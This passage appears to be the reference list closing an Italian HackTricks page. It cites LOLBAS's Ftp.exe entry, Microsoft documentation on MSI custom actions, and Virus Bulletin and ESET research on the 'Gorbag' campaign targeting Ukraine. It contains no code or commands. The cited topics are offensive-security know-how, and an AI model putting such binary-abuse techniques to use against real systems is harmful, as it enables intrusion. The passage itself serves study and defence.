- [14] [LOLBAS - Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn - Tipo di azione personalizzata 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn - Opzioni di elaborazione dei valori restituiti delle azioni personalizzate](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin - Gorbag: gli orchi al confine (white paper)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [Ricerca ESET - Gorbag: gli orchi al confine raccolgono informazioni di intelligence dall'Ucraina](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
